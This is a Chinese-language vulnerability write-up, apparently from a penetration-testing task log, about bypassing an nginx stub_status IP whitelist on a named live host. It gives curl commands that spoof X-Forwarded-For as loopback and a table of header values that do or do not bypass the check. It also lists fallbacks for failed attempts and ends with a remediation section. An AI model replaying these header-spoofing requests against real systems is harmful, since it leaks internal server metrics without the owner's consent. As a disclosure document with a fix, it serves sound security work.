# nginx stub_status 的 IP 白名单信任了 X-Forwarded-For：一个请求头即绕过

实例：https://ephemeral.duelbits.com/nginx_status（CloudFront → 源站 nginx）
来源：task#242 / finding_id=3349（verified / confirmed / medium）

## 1. 现象

```bash
# 基线：403（该 location 存在，不是 404）
curl -sS --noproxy '*' -A "$UA" https://<host>/nginx_status -o /dev/null -w '%{http_code} %{size_download}\n'
# → 403 548
# 响应体是 nginx 自己的 403 页：<hr><center>nginx</center>，且 x-cache: Error from cloudfront

# 加一个头：200 且拿到内部运行指标
curl -sS --noproxy '*' -A "$UA" -H 'X-Forwarded-For: 127.0.0.1' -D - https://<host>/nginx_status
```
```text
HTTP/2 200
content-type: text/plain
content-length: 115
x-cache: Miss from cloudfront

Active connections: 6
server accepts handled requests
 1987707 1987707 2089802
Reading: 0 Writing: 1 Waiting: 5
```

## 2. 成因

白名单不是用 socket 对端地址判的，而是取了请求头 `$http_x_forwarded_for`。
判定依据是**行为差分**（不看配置）：只有 `X-Forwarded-For` 最左段是 `127.0.0.1` / `::1` 才放行。

## 3. 绕过指纹（精确到「取最左段、只认 loopback」）

| 头 | 结果 |
|---|---|
| 无头 | 403 / 548B |
| `X-Forwarded-For: 127.0.0.1` | **200 / 115B** |
| `X-Forwarded-For: 127.0.0.1, 1.2.3.4` | **200**（取最左段） |
| `X-Forwarded-For: ::1` | **200** |
| `X-Forwarded-For: 10.0.0.1, 127.0.0.1` | 403（最左段不是 loopback） |
| `X-Forwarded-For: 127.0.1.1` / `192.168.0.1` / `172.16.0.1` / `0.0.0.0` | 403 |
| `X-Real-IP: 127.0.0.1` / `X-Originating-IP: 127.0.0.1` | 403（用的是 XFF，不是 real_ip 模块） |

## 4. 判据

1. 无头 → 403，且 403 页是 nginx 原生格式（存在 `nginx` 页脚）⇒ location 存在但被拒；
2. 只加一个头 → 200 + `Active connections / server accepts handled requests / Reading Writing Waiting` 五段文本 ⇒ 真 stub_status；
3. **必须证明是实时**：连发 3 次间隔 1s，`accepts` 单调递增（本例 1987707 → 1989347 → 1989351）；`x-cache: Miss`。

## 5. 无缓存放大（顺带确认）

先带 XFF 拿 200，再不带 XFF 请求仍是 403（`x-cache: Error from cloudfront`）
⇒ `X-Forwarded-For` 不在 CloudFront 缓存键内，泄露只对能发该头的请求者可见，不能靠缓存污染扩散。

## 6. 失败/降级原因

| 现象 | 原因 |
|---|---|
| 403 且页脚不是 nginx | 前面某层（CDN/WAF）拦的，没到源站 |
| 404 | 该 location 不存在（路径可能换成 `/status`、`/basic_status`） |
| 200 但内容不是五段文本 | 被应用层兜底接管了（假命中） |
| `X-Forwarded-For` 无效 | 该站白名单用 socket 对端（正常写法），换 `Host: 127.0.0.1` / 直连源站 IP 再试 |
| 000 / TLS EOF | 走代理了，加 `--noproxy '*'` |

## 7. 影响与修复

- 泄露实时连接数、累计 accepts/handled/requests、读写等待队列 ⇒ 源站存活、负载、是否在被打的直接证据；
  并证明「该源站真实存在且未做回源白名单」（可与源站 IP 定位结论联动）。
- 仅信息泄露，无读写能力 ⇒ 定 medium。
- 修复：白名单用 `allow` 基于 socket 地址（或 real_ip 模块 + `set_real_ip_from` 限定可信代理）；
  绝不把 `$http_x_forwarded_for` 直接当白名单来源；stub_status 只监听内网/unix socket。